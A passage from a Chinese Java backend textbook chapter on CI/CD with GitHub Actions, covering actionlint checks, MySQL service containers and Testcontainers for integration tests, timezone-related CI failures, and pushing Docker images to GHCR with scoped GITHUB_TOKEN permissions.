 "actions/setup-java@v4". available inputs are "architecture", "cache", ..., "java-version", ... \[action\]

examples/broken/ci-typos.yml:25:31: property "ref\_nam" is not defined in object type {action: string; ...; ref: string; ref\_name: string; ...} \[expression\]

examples/broken/ci-typos.yml:28:43: got unexpected character '"' while lexing end marker }}, expecting '}'. do you mean string literals? only single quotes are

 available for string delimiter \[expression\]

### 发现问题时 actionlint 的退出码为 1，可以直接用它让脚本或 CI 失败。每条报错的格式都是 文件:行:列: 说 明 \[规则名\] ，方括号中的规则名可以在 actionlint 文档中查到详细解释。

六个错误，每一个推送到 GitHub 后都会造成麻烦：键名写成 branch 会让整个工作流文件无效，测试一步也 不会运行，错误提示只出现在 Actions 页面上； ubuntu-lastest 会让 job 一直排队，等一台永远不会出现的 runner； setup-java 缺少必填的 distribution 会在运行时失败； github.ref\_nam 不存在，表达式求值为 空字符串，日志里悄悄打印出空值；最后一个少了一个 } ，表达式没有闭合。actionlint 能检查 action 输 入，是因为它内置了一份常用 action 各主版本的输入清单，所以对 actions/setup-java@v4 这类常用 action 很准确，对清单之外的 action 则只检查格式。

### 常见错误 以为“推送之后 GitHub 会报错”，所以不做本地检查

**错误做法**：工作流写完直接推送，等着看 PR 上的结果。**后果**：工作流文件本身有错误时，PR 页面上往 往什么都没有，既没有红色也没有绿色：键名拼错让文件无效，错误只出现在 Actions 页面；分支名写 成 master 这类“合法但不匹配”的写法，则连错误都没有。你以为 CI 一直在保护 main，其实它从来 没有运行过。**正确做法**：提交前运行 actionlint（还可以把它加入 CI，见练习 53-18）；第一次添加或 修改触发条件后，亲眼确认 Actions 页面出现了运行记录、PR 上出现了检查。

### 调试训练 工作流从来没有运行过

### 现象（Symptom）：提交了 ci.yml ，推送到 main 后 Actions 页面没有它的运行记录，PR 页面也没

### 有任何检查。

### 错误信息（Error Message）：

（没有任何错误信息；本地执行 actionlint 也没有任何输出）

### 可能原因（Possible Causes）：1. 文件路径不对，例如 .github/workflow/ci.yml 或放在了子目录

### 里；2. on: 中的分支名与实际不符，例如写成了 master ，而仓库的默认分支是 main ；3. 设置了 paths 过滤，而这次提交只改了被排除的文件；4. 提交信息中含有 \[skip ci\] 等跳过指令；5. 仓库在

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

Settings → Actions 中禁用了 Actions，或者这是一个 fork 仓库，fork 中的工作流默认需要手动启 用；6. 手动触发的 `workflow_dispatch` 工作流还没有合并到默认分支，Actions 页面不会出现 Run workflow 按钮。

**排查过程（Investigation）**：1. 在仓库网页上确认文件的完整路径是 `.github/workflows/ci.yml` ；2. actionlint 没有报错，说明语法与键名都合法，问题在“条件不匹配”；3. 逐项对照 `on:` ：这次推送的 分支是什么（ `git branch --show-current` ），标签是什么，改了哪些文件（ `git show --stat` ）；4. 用 `git log -1` 查看提交信息中有没有跳过指令；5. 在仓库首页确认默认分支的名字。 **根本原因（Root Cause）**：工作流是从一篇旧教程复制的，写的是 `branches: [master]` ，而这个仓库 按第 17 章的约定使用 `main` 。语法完全合法，只是没有任何一次推送匹配这个条件，所以 GitHub 认为 没有工作流需要运行，静态检查也发现不了。

**修复（Fix）**：

**YAML**

```
on:
  push:
    branches: [main]  pull_request:
    branches: [main]
```

**预防（Prevention）**：复制别人的工作流时逐行核对触发条件；第一次添加工作流时，故意推送一个提 交确认它真的运行了；配置分支保护的必需检查后（53.9 节），检查从未上报会让 PR 无法合并，这类 问题会立即暴露。

### 53.6 在 CI 中运行依赖服务的测试 SHOULD KNOW

### 53.6.1 先把单元测试与集成测试分开 SHOULD KNOW

单元测试和切片测试不需要任何外部服务，在哪里都能跑； `ProductMapperIntegrationTest` 要执行真实的 SQL， `ApplicationSmokeIntegrationTest` 要启动完整的 Spring 上下文并检查数据库健康状态，它们离不开 MySQL。如果混在一起，没有数据库的开发者每次执行 `mvn verify` 都会失败。配套工程沿用 LearnHub 的 做法（第 62–65 章），用 JUnit 5 的标签与 Maven profile 把两类测试分开：

`pom.xml`**（节选）** **XML** `<properties>`

 ` <!-- JUnit 5  `_标签表达式：默认排除需要数据库的集成测试，_` -Pintegration  `_时只运行它们_`  --> ` `<test.groups>!integration</test.groups>`

```
</properties>
<plugin>
  <groupId>org.apache.maven.plugins</groupId>
  <artifactId>maven-surefire-plugin</artifactId>  <configuration>
    <groups>${test.groups}</groups>  </configuration>
</plugin><profile>
  <id>integration</id>
```

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

 \<properties\> \<test.groups\>integration\</test.groups\>

 _\<!-- 规范、覆盖率与静态分析已经在 build 任务中执行过，这里不再重复 --\>_ \<jacoco.skip\>true\</jacoco.skip\>

 \<checkstyle.skip\>true\</checkstyle.skip\> \<spotbugs.skip\>true\</spotbugs.skip\>

 \</properties\> \</profile\>

### surefire 的 groups 参数接受 JUnit 5 的标签表达式：默认值 !integration 表示“运行所有没有 integration 标签的测试”； mvn -B verify -Pintegration 激活 profile 后，表达式变成 integration ，只 运行集成测试。集成测试类上标注 @Tag("integration") ，类名仍然以 Test 结尾：

**src/test/java/com/example/minimall/mapper/ProductMapperIntegrationTest.java（节选）** **Java**

@Tag("integration") @MybatisTest

@AutoConfigureTestDatabase(replace = AutoConfigureTestDatabase.Replace.NONE) @Sql("/sql/products-it.sql")

class ProductMapperIntegrationTest {

 @Autowired private ProductMapper productMapper;

 @Test void findsProductById() {

 Product product = productMapper.findById(9001L).orElseThrow();

 assertThat(product.getName()).isEqualTo("CI 测试商品"); assertThat(product.getPrice()).isEqualByComparingTo("99.00");

 } }

@AutoConfigureTestDatabase(replace = NONE) 告诉 @MybatisTest 不要换成内嵌数据库，而是使用配置中的 真实数据源； @Sql 在每个测试前执行 products-it.sql ：CI 中的 MySQL 容器是空库，脚本先按 MiniMall 标准表结构 CREATE TABLE IF NOT EXISTS products ，再插入一条测试商品。 @MybatisTest 默认让每个测试 在事务中运行并在结束后回滚，所以插入的数据不会残留。 findById 按第 33 章的约定返回 Optional\<Product\> ，测试用 orElseThrow() 取出结果：查不到时测试直接失败；另一个测试方法断言 findById(-1L) 返回空的 Optional 。真实项目中表结构由 Flyway 迁移脚本创建（第 52 章），集成测试顺 便验证了迁移脚本本身，LearnHub 的 FlywayMigrationIntegrationTest 就是这样做的。

### 常见错误 集成测试类命名为 \*IT ，却交给 surefire 运行

**错误写法**：把测试类命名为 ProductMapperIT ，仍然用上面的 surefire 配置运行 -Pintegration 。**后** **果**：第 18.10.3 节讲过，surefire 只认 Test\* 、 \*Test 、 \*Tests 、 \*TestCase 这几种类名， \*IT 是 failsafe 插件的约定。笔者把类名改成 ProductMapperIT 后运行，构建照样成功，但结果从 3 个测试变 成了 1 个：

\[INFO\] Running com.example.minimall.ApplicationSmokeIntegrationTest \[INFO\] Tests run: 1, Failures: 0, Errors: 0, Skipped: 0

\[INFO\] BUILD SUCCESS

### Mapper 测试被悄悄跳过，CI 是绿的，保护却消失了。正确写法：二选一并保持一致。要么像本章一样 用标签区分、类名以 Test 结尾；要么采用 Maven 的标准分工，由 maven-failsafe-plugin 在

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### integration-test 与 verify 阶段运行 \*IT 。另外养成一个习惯：每次调整测试配置后，看一眼 Tests run: 的数量是否符合预期。

## 53.6.2 services ：在 job 旁边启动 MySQL SHOULD KNOW

### 服务容器（service container） 是 GitHub Actions 为某个 job 临时启动的 Docker 容器，job 开始前启 动，job 结束后销毁，非常适合提供数据库、缓存这类测试依赖。最终版 ci.yml 中的集成测试 job：

**.github/workflows/ci.yml（节选）** **YAML**

 integration-test: name: Integration tests (MySQL)

 runs-on: ubuntu-latest needs: build

 timeout-minutes: 20 services:

 mysql: image: mysql:8.4

 env: MYSQL\_ROOT\_PASSWORD: root

 MYSQL\_DATABASE: minimall MYSQL\_USER: minimall

 MYSQL\_PASSWORD: minimall123 ports:

 - 3306:3306 options: \>- --health-cmd="mysqladmin ping -h 127.0.0.1 -uroot -proot"

 --health-interval=5s --health-timeout=5s

 --health-retries=20 env:

 _# 容器只在本次 job 中存在，测试账号可以明文；生产凭据必须放进 Secrets_ SPRING\_DATASOURCE\_URL: jdbc:mysql://127.0.0.1:3306/minimall?serverTimezone=UTC SPRING\_DATASOURCE\_USERNAME: minimall

 SPRING\_DATASOURCE\_PASSWORD: minimall123 steps:

 - uses: actions/checkout@v4

 - uses: actions/setup-java@v4 with:

 distribution: temurin java-version: '21'

 cache: maven

 - name: Run integration tests run: mvn -B verify -Pintegration

### 逐段说明：

- needs: build ：单元测试都没通过，就没必要再花时间启动数据库。 timeout-minutes: 20 防止测试卡死 时 job 一直占着 runner，默认的上限是 360 分钟。
- services.mysql ： mysql 是服务的标签名， image: mysql:8.4 与全书版本一致； env 是传给 MySQL 镜 像的环境变量，镜像第一次启动时据此设置 root 密码、创建 minimall 库和 minimall 账号并授予它这 个库的全部权限。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

- `ports: - 3306:3306` ：把容器的 3306 端口映射到 runner 的 3306 端口。我们的 step 直接运行在 runner 上，只能通过 `127.0.0.1:3306` 访问它（53.6.3 节）。
- `options` ：传给 `docker create` 的额外参数，这里配置**健康检查**。runner 会等所有服务容器的状态变成 healthy，才开始执行第一个 step；没有健康检查时，容器一启动就开始跑测试，MySQL 还在初始化， 测试就会报连接失败。
- job 级别的 `env` ：Spring Boot 的宽松绑定（第 30 章）会把 `SPRING_DATASOURCE_URL` 映射为 `spring.datasource.url` ，环境变量的优先级高于 `application.yml` ，所以不改任何代码就让测试连上了 服务容器。

**深入原理** **为什么健康检查要写** `-h 127.0.0.1` MySQL 官方镜像第一次启动时，入口脚本会先启动一个**不监听 TCP 端口**的临时服务器，执行建库、建 用户等初始化工作，完成后关掉它，再启动正式的服务器。 `mysqladmin ping` 在不写 `-h` 时通过 Unix 套接字连接，临时服务器就能让它成功，健康检查过早地报告 healthy，紧接着的测试却连不上 TCP 端 口。写成 `-h 127.0.0.1` 强制走 TCP，只有正式服务器开始监听后才会成功，与测试使用的连接方式完 全一致。

另外， `mysqladmin ping` 的退出码只反映“服务器是否在运行”，即使密码错误、连接被拒绝，只要服 务器活着它也返回 0。这里带上 `-uroot -proot` 只是让日志更干净。

### 53.6.3 两种网络方式： `localhost` 与服务名 SHOULD KNOW

服务容器怎样被访问，取决于 job 本身运行在哪里：

| **job 运行的位置** | **怎样访问 MySQL** | **是否需要** `ports` |
| --- | --- | --- |
| 直接在 runner 上（本章的写法） | `127.0.0.1:3306` （映射到 runner 的端口） | 需要 |
| 在容器中（job 写了 `container:` ） | 服务标签名 `mysql:3306` | 不需要 |

第二种写法让 job 自己运行在 `maven:3.9-eclipse-temurin-21` 镜像中，runner 会把 job 容器和服务容器放 进同一个 Docker 网络，服务的标签名就是主机名（与第 51 章 Compose 中“服务名即主机名”的原理相 同）：

`examples/workflows/03-container-job.yml`**（节选）** **YAML** `jobs:`

```
  integration-test:
    runs-on: ubuntu-latest
    container: maven:3.9-eclipse-temurin-21    services:
      mysql:
        image: mysql:8.4
```

 ` # env  `_与_`  options  `_同上，不需要_`  ports ` `env:`

```
      SPRING_DATASOURCE_URL: jdbc:mysql://mysql:3306/minimall?serverTimezone=UTC
```

需要 Redis 时，再加一个服务即可（ `examples/workflows/02-services.yml` ）：镜像 `redis:7.4` ，端口 `6379:6379` ，健康检查命令 `redis-cli ping` ，并用环境变量 `SPRING_DATA_REDIS_HOST: 127.0.0.1` 告诉 Spring Boot 连接地址。两个服务容器并行启动，都健康之后 step 才开始执行。服务容器依赖 Docker，所 以只能在 Linux runner 上使用。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

## 53.6.4 Testcontainers：让测试自己启动容器 SHOULD KNOW

### 另一条路是第 49 章的 Testcontainers：由测试代码自己启动容器，Spring Boot 3.1+ 的 @ServiceConnection 自动把容器的地址、账号注入数据源。

**ProductMapperContainerTest.java（示意，需要 Docker 才能运行）** **Java**

@Tag("integration") @Testcontainers

@MybatisTest @AutoConfigureTestDatabase(replace = AutoConfigureTestDatabase.Replace.NONE)

@Sql("/sql/products-it.sql") class ProductMapperContainerTest {

 @Container @ServiceConnection

 static MySQLContainer\<?\> mysql = new MySQLContainer\<\>("mysql:8.4");

 _// 测试方法与 ProductMapperIntegrationTest 相同_ }

GitHub 托管的 Ubuntu runner 预装并启动了 Docker，所以这样的测试在 CI 中无需任何 services 配置， mvn -B verify -Pintegration 就能运行，LearnHub 的集成测试 job 就是这样写的。笔者的验证环境没有 Docker，这段代码（Testcontainers 1.21.4）编译通过，运行时报 Could not find a valid Docker environment ，与第 49 章描述的一致。

| **对比项** | **services** | **Testcontainers** |
| --- | --- | --- |
| 容器由谁启动 | 工作流（YAML） | 测试代码（Java） |
| 本地运行 | 需要自己准备数据库 | 本地有 Docker 即可，与 CI 完全一致 |
| 配置位置 | 每个 CI 平台写法不同 | 与 CI 平台无关 |
| 适合 | 简单依赖、没有 Docker 的开发机 | 依赖多、希望本地与 CI 一致 |

### 两者也可以并存：本地连接自己安装的数据库，CI 用服务容器或 Testcontainers。无论哪种，关键都是测试 只通过 spring.datasource.\* 配置获取连接，而不是在代码里写死地址。

## 53.6.5 本机验证：用同一组环境变量运行集成测试 SHOULD KNOW

### 工作流中的命令可以在本机原样重现。笔者用本机的一个 MySQL 8.4.11 实例代替服务容器，同样通过这三

### 个环境变量传入连接信息（笔者按本机实例的实际端口、库名与账号填写，下面按读者环境写作 3306 与 minimall 账号）：

**Shell**

SPRING\_DATASOURCE\_URL='jdbc:mysql://127.0.0.1:3306/minimall?serverTimezone=UTC' \\ SPRING\_DATASOURCE\_USERNAME=minimall SPRING\_DATASOURCE\_PASSWORD=minimall123 \\

mvn -B verify -Pintegration

### 运行结果（节选）：

\[INFO\] Skipping JaCoCo execution because property jacoco.skip is set. \[INFO\] Running com.example.minimall.ApplicationSmokeIntegrationTest

... HikariPool-1 - Start completed. \[INFO\] Running com.example.minimall.mapper.ProductMapperIntegrationTest

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions \[INFO\] Tests run: 3, Failures: 0, Errors: 0, Skipped: 0

\[INFO\] Spotbugs plugin skipped \[INFO\] BUILD SUCCESS

\[INFO\] Total time: 26.537 s

profile 生效了：JaCoCo 与 SpotBugs 被跳过，只运行了 3 个集成测试。测试结束后到数据库中查询，

| products 表中没有残留的测试数据，说明事务回滚也按预期工作。 |  |  |
| --- | --- | --- |
| **调试训练** | **集成测试全部报连接失败** |  |
|  | **现象（Symptom）**： Integration tests (MySQL) |  job 失败，3 个集成测试 1 个失败、2 个报错。 |

**错误信息（Error Message）**：笔者把端口改成一个没有服务监听的端口重现了这个故障，运行结果 （节选）：

org.springframework.jdbc.CannotGetJdbcConnectionException: Failed to obtain JDBC Connection Caused by: com.mysql.cj.jdbc.exceptions.CommunicationsException: Communications link failure Caused by: java.net.ConnectException: Connection refused: getsockopt

\[ERROR\] ApplicationSmokeIntegrationTest.healthIsUpWithRealDatabase:28 Status expected:\<200\> but was:\<503\>

\[ERROR\] Tests run: 3, Failures: 1, Errors: 2, Skipped: 0

**可能原因（Possible Causes）**：1. 漏写了 ports ，job 直接运行在 runner 上却无法访问容器；2. 主 机名写错：job 在 runner 上却用了服务名 mysql ，或者 job 在容器中却用了 127.0.0.1 ；3. 没有健康 检查，测试在 MySQL 初始化完成前就开始了；4. 环境变量名拼错（如 SPRING\_DATASOURCE\_UR ），应用 仍在连接 application.yml 中的默认地址；5. 账号或库名与服务容器的 env 不一致。 **排查过程（Investigation）**：1. 看 Caused by 的最底层： Connection refused 说明端口上根本没有服 务，如果是 Access denied 则是账号密码问题；2. 展开 job 日志开头的 Initialize containers 部分，确 认 MySQL 容器启动并变为 healthy；3. 对照 53.6.3 节的表格检查“job 在哪里运行”和“用什么主机 名”是否匹配；4. 在测试 step 之前临时加一步 mysql -h 127.0.0.1 -uminimall -pminimall123 -e 'SELECT VERSION()' （runner 预装了 MySQL 客户端），把“网络是否通”和“应用配置是否对”分开 验证。

**根本原因（Root Cause）**：本例是端口不通。健康检查返回 503 也印证了这一点： ApplicationSmokeIntegrationTest 访问 /actuator/health ，数据库健康指示器为 DOWN，整体状态 随之变为 DOWN，HTTP 状态码为 503。

**修复（Fix）**：

**YAML**

 services: mysql:

 image: mysql:8.4 ports:

 - 3306:3306 env:

 SPRING\_DATASOURCE\_URL: jdbc:mysql://127.0.0.1:3306/minimall?serverTimezone=UTC

**预防（Prevention）**：服务容器一律配置健康检查；连接信息只通过 SPRING\_DATASOURCE\_\* 环境变量 注入；保留一个像 ApplicationSmokeIntegrationTest 这样只检查健康状态的冒烟测试，它失败时几乎 总能直接指向环境问题。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 53.6.6 本地通过、CI 失败：环境差异清单 MUST KNOW

CI 的价值之一，就是把“只在我电脑上成立”的假设暴露出来。遇到“本地全绿、CI 变红”时，按下面的清 单逐项对照：

| **差异** | **本地（常见的 Windows 开发机）** | **CI（GitHub 托管的Ubuntu）** | **典型症状** |
| --- | --- | --- | --- |
| 时区 | 本机时区，如 UTC+8 | UTC | 与日期、时间相关的断言差 8 小时或差一天 |
| 文件名大小写 | 不区分 | 区分 | `@Sql("/sql/Products-IT.sql")` 在 CI 上找不到文件 |
| 测试执行顺序 | 测试类大致按字母顺序执行 | 按 Linux 文件系统的遍历顺序 | 共享静态状态的测试时好时坏 |
| 环境变量 | 你配置过的各种变量 | 只有工作流中声明的 | 依赖某个本机变量的测试失败 |
| 本地仓库 | `~/.m2` 中有手工安装的 JAR | 只有能从仓库下载的依赖 | 依赖解析失败 |
| 换行符与权限 | CRLF，没有可执行位 | LF，区分可执行位 | `mvnw: Permission denied` 、脚本报 `$'\r'`错误 |

**调试训练** **订单号测试本地通过，CI 失败** **现象（Symptom）**：开发者修改了 `OrderNoGenerator` ，本地 `mvn -B verify` 全部通过，推送后 CI 的 `Build and test` 失败。

**错误信息（Error Message）**：笔者用环境变量 `JAVA_TOOL_OPTIONS=-Duser.timezone=UTC` 让本机的 JVM 使用 CI 的时区，重现了失败，运行结果（节选）：

```
Picked up JAVA_TOOL_OPTIONS: -Duser.timezone=UTC
[ERROR] Tests run: 1, Failures: 1, Errors: 0, Skipped: 0, Time elapsed: 0.518 s
  <<< FAILURE! -- in com.example.minimall.service.OrderNoGeneratorTestjava.lang.AssertionError:
Expecting actual:
  "20260315083000123932289"
to start with:
  "20260315163000123"
```

**可能原因（Possible Causes）**：1. 代码或测试依赖 JVM 默认时区；2. 测试依赖“当前时间”；3. 断 言值是照着本机运行结果抄下来的。

**排查过程（Investigation）**：1. 期望值与实际值恰好相差 8 小时（16:30 与 08:30），立即怀疑时区；

2. 在本机用 `-Duser.timezone=UTC` 运行，同样失败，确认与 CI 无关、与时区有关；3. 查看修改： `OrderNoGenerator` 的格式化器从 `withZone(ZoneOffset.UTC)` 被改成了

`withZone(ZoneId.systemDefault())` ，测试的期望值 `163000` 也是开发者照着本机（UTC+8）的输出写 的。

**根本原因（Root Cause）**：订单号的时间部分依赖运行机器的默认时区，违反了全书“应用统一使用 UTC”的约定（第 13 章 13.11.2 节）；而测试在开发者的时区下恰好通过，把错误固化成了“正确答 案”。

**修复（Fix）**：

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

**Java**

private static final DateTimeFormatter TIME\_PART = DateTimeFormatter.ofPattern("yyyyMMddHHmmssSSS").withZone(ZoneOffset.UTC); _// 测试：Clock.fixed(Instant.parse("2026-03-15T08:30:00.123Z"), ZoneOffset.UTC)_

_// 期望前缀 "20260315083000123"，在任何时区运行结果都相同_

### 预防（Prevention）：代码中不出现 ZoneId.systemDefault() 与无参的 LocalDateTime.now() ，“当

### 前时间”统一来自注入的 Clock （第 48 章）；期望值从需求推导，不要照抄某台机器的输出；对时区 敏感的模块，可以在本机用 -Duser.timezone=UTC 多跑一遍。

### 53.7 构建并推送 Docker 镜像到 GHCR MUST KNOW

## 53.7.1 GHCR 与 GITHUB\_TOKEN MUST KNOW

### GHCR（GitHub Container Registry，GitHub 容器镜像仓库） 是 GitHub 提供的镜像仓库，地址为

### ghcr.io ，镜像名格式是 ghcr.io/用户名或组织名/镜像名:标签 ，例如 ghcr.io/minimall- team/minimall:sha-1a2b3c4 。选择它的理由很实际：与代码在同一个平台，在工作流中直接用 GITHUB\_TOKEN 登录，不需要另外申请和保存镜像仓库的密码。

### 需要知道的几条规则（依据 GitHub 官方文档）：

- 在工作流中用 GITHUB\_TOKEN 推送，job 必须拥有 packages: write 权限。
- 从工作流用 GITHUB\_TOKEN 推送的镜像会**自动关联到当前仓库**，仓库主页右侧的 Packages 区域会显示 它。
- 镜像**第一次推送时默认是私有的**，可以在镜像的 Package settings 中改为公开。
- 在工作流之外（例如服务器上）拉取私有镜像，需要一个带 read:packages 权限的 personal access token（classic），用 docker login ghcr.io 登录。GitHub Packages 只支持 classic 类型的令牌。

## 53.7.2 docker job 逐段解释 MUST KNOW

### 镜像按第 51 章的多阶段 Dockerfile 构建。与 CI 相关的只有两点：构建阶段跳过测试和质量检查，因为同一 次提交的 build job 刚刚完整执行过；运行阶段只保留 JRE 与 JAR，并以非 root 用户运行：

**Dockerfile（注释有删减）** **Dockerfile**

_# syntax=docker/dockerfile:1_ FROM maven:3.9-eclipse-temurin-21 AS build

WORKDIR /workspace COPY pom.xml .

RUN mvn -B -q dependency:resolve dependency:resolve-plugins COPY src ./src

_# 测试与质量门禁已在 CI 的 build 任务中执行过，这里只打包_ RUN mvn -B -q package -DskipTests -Dcheckstyle.skip -Dspotbugs.skip -Djacoco.skip

FROM eclipse-temurin:21-jre WORKDIR /app

RUN groupadd --system minimall && useradd --system --gid minimall --no-create-home minimall COPY --from=build /workspace/target/minimall.jar app.jar

USER minimall EXPOSE 8080

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

ENV JAVA\_TOOL\_OPTIONS="-XX:MaxRAMPercentage=75.0 -XX:+ExitOnOutOfMemoryError -Duser.timezone=UTC" ENTRYPOINT \["java", "-jar", "/app/app.jar"\]

### 本机没有 Docker，笔者在一个只包含 pom.xml 与 src/ 的干净目录（模拟 .dockerignore 过滤后的构建上 下文）中，用一个全新的空本地仓库（相当于容器里空的 /root/.m2 ）依次执行了这两条 Maven 命令，都成 功并生成了 target/minimall.jar ；第二条命令只额外下载了插件 dependencies 中指定的 Checkstyle

### 14.4.0 及其依赖，其余依赖都来自第一条命令，所以它和第 51 章一样不加 -o 。再用 java -jar 启动这个 JAR（连接本机 MySQL）， /actuator/health 返回 {"status":"UP"} 。下面是 ci.yml 中构建并推送镜像的 job：

**.github/workflows/ci.yml（节选）** **YAML**

 docker: name: Build and push image

 runs-on: ubuntu-latest needs: \[build, integration-test\]

 if: github.event\_name == 'push' timeout-minutes: 30

 permissions: contents: read

 packages: write steps:

 - uses: actions/checkout@v4

 - name: Set up Docker Buildx uses: docker/setup-buildx-action@v3

 - name: Log in to GHCR uses: docker/login-action@v3

 with: registry: ghcr.io

 username: ${{ github.actor }} password: ${{ secrets.GITHUB\_TOKEN }}

 _# main：sha-1a2b3c4 与 latest；标签 v1.2.0：sha-xxxxxxx、1.2.0 与 1.2_ - name: Extract image metadata

 id: meta uses: docker/metadata-action@v5

 with: images: ghcr.io/${{ github.repository }}

 flavor: latest=false tags: \|

 type=sha type=semver,pattern={{version}}

 type=semver,pattern={{major}}.{{minor}} type=raw,value=latest,enable={{is\_default\_branch}}

 - name: Build and push uses: docker/build-push-action@v6

 with: context: .

 push: true tags: ${{ steps.meta.outputs.tags }}

 labels: ${{ steps.meta.outputs.labels }} cache-from: type=gha

 cache-to: type=gha,mode=max

### 逐段说明：

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

- `needs: [build, integration-test]` **与** `if: github.event_name == 'push'` ：只有两类测试都通过才构建 镜像；PR 触发的运行会跳过这个 job，因为未合并的代码不应该产出可部署的镜像。由于 `on.push` 只包 含 `main` 分支和 `v*.*.*` 标签，“是 push 事件”就等于“合并到了 main 或发布了版本”。
- **job 级别的** `permissions` ：它会**替换**工作流顶层的 `contents: read` ，所以 `contents: read` 必须再写一 遍，否则 checkout 没有读取权限。
- `docker/setup-buildx-action` ：创建一个 BuildKit 构建器。后面的 `cache-from/cache-to: type=gha` 需要 它。
- `docker/login-action` ： `github.actor` 是触发运行的用户名，密码就是 `GITHUB_TOKEN` 。
- `docker/metadata-action` ：根据事件计算镜像标签与标签元数据（label），通过 `id: meta` 以

### `steps.meta.outputs.tags` 输出。它会自动把镜像名转成小写（镜像名不允许大写字母），还会生成 `org.opencontainers.image.source` 、 `org.opencontainers.image.revision` 等 label，记录镜像来自哪个 仓库的哪次提交。

- `docker/build-push-action` ：用当前目录的 Dockerfile 构建并推送。 `cache-from/cache-to: type=gha` 把

镜像各层缓存到 GitHub Actions 的缓存服务， `pom.xml` 没变时下载依赖那一层直接命中，镜像构建快很 多； `mode=max` 连多阶段构建中间阶段的层也一起缓存。注意 `type=gha` 只保存镜像层，**不保存** BuildKit 的缓存挂载 `RUN --mount=type=cache` （Docker 官方文档在 GitHub Actions 缓存一节专门说明了这一 点）。托管 runner 每次都是新的构建器，缓存挂载总是空的，所以这里的 Dockerfile 把依赖下载在镜像 层里，而不是用第 51 章提到的缓存挂载。

### 53.7.3 镜像标签策略 MUST KNOW

| **触发方式** | **生成的标签** | **用途** |
| --- | --- | --- |
| 合并到 main（提交 `1a2b3c4…` ） | `sha-1a2b3c4` 、 `latest` | 每次提交一个不可变的标签，可追溯到具体代码 |
| 推送标签 `v1.2.0` （第 17 章） | `sha-xxxxxxx` 、 `1.2.0` 、 `1.2` | 正式版本， `1.2` 总是指向 1.2 系列的最新修订版 |
| PR | 不构建镜像 | 未合并的代码不产出制品 |

`type=sha` 生成 `sha-` 加 7 位短提交号的标签； `type=semver` 只在推送语义化版本标签时生效， `{{version}}` 去掉前缀 `v` ； `type=raw,value=latest,enable={{is_default_branch}}` 只在默认分支上生成 `latest` 。 metadata-action 默认还会在推送版本标签时自动加上 `latest` ，这里用 `flavor: latest=false` 关掉它，让 `latest` 的含义只有一个：main 的最新构建。

### 常见错误 用 `latest` 部署生产

### 错误写法：服务器上的 `compose.yaml` 写 `image: ghcr.io/minimall-team/minimall:latest` ，部署就是

### `docker compose pull && docker compose up -d` 。后果： `latest` 是一个随时会移动的指针，你无法从 它看出线上运行的是哪次提交；两台服务器在不同时间拉取，可能运行着不同的代码；想回滚时，上一 个版本的 `latest` 已经不存在了。正确写法：部署时总是指定不可变的标签，如 `sha-1a2b3c4` 或

### `1.2.0` ，并把当前部署的标签记录下来，回滚就是“部署上一个记录的标签”（53.8 节的 `deploy.sh` 正 是这样做的）。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

**开发者思维** **在镜像里再构建一次，还是复用 build job 的 JAR？** 本章的 Dockerfile 在镜像里重新执行了一次 `mvn package` ，镜像只依赖源代码，任何人在任何机器上 `docker build` 都能得到同样的结果，这也是第 51 章推荐的写法。另一种做法是让 `build` job 用 `actions/upload-artifact` 上传 JAR， `docker` job 用 `actions/download-artifact` 下载，Dockerfile 只做 `COPY target/minimall.jar` ：省去一次编译，并保证镜像里的就是测试过的那个 JAR，代价是 Dockerfile 离开 CI 就不能单独使用。两种做法都正确，团队统一一种即可；无论哪种，“同一个镜像部 署到所有环境”这一点不能变。

**调试训练** **推送 GHCR 返回 403** **现象（Symptom）**： `Build and push` 步骤在镜像构建完成、开始推送时失败。

**错误信息（Error Message）**：以下为典型报错（依据 Docker Buildx 的报错格式整理，不是本机输 出，不同 Buildx 版本的前缀略有差异）：

```
ERROR: failed to push ghcr.io/minimall-team/minimall:sha-1a2b3c4:unexpected status from POST request to
https://ghcr.io/v2/minimall-team/minimall/blobs/uploads/: 403 Forbidden
```

**可能原因（Possible Causes）**：1. job 没有 `packages: write` 权限；2. 同名的镜像包之前从命令行或 别的仓库推送过，没有关联到当前仓库， `GITHUB_TOKEN` 对它没有写权限；3. 这是来自 fork 的 PR 触发 的运行， `GITHUB_TOKEN` 只有只读权限；4. 组织策略禁止 Actions 向包写入。

**排查过程（Investigation）**：1. 先用 actionlint 检查：笔者对 `examples/broken/missing-packages-` `permission.yml` （顶层只有 `contents: read` 、job 没有声明 `packages: write` ）运行 actionlint，没有 任何输出，退出码为 0。语法完全正确，权限是否足够只有运行时才知道，静态检查帮不上忙；2. 展开 失败 job 日志开头的 Set up job 部分，GitHub 会列出本次 `GITHUB_TOKEN` 实际拥有的权限，确认其中 是否有 Packages: write；3. 若权限正确仍然 403，打开镜像的 Package settings，查看 Manage Actions access 中是否包含当前仓库。

**根本原因（Root Cause）**：本例是第 1 种：工作流顶层只声明了 `contents: read` ，其余权限（包括 `packages` ）都变成了 `none` 。

**修复（Fix）**：

**YAML**

```
  docker:
    permissions:
      contents: read      packages: write
```

若是第 2 种原因，在 Package settings 的 Manage Actions access 中添加当前仓库并授予 Write 角 色，或删除旧的镜像包后由工作流重新创建。

**预防（Prevention）**：顶层权限保持只读，需要写权限的 job 单独声明且只声明需要的那一项；镜像包 从一开始就只由工作流推送。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 53.8 通过 SSH 自动部署与 Secrets 管理 SHOULD KNOW

### 53.8.1 部署链路：从按钮到新版本上线 SHOULD KNOW

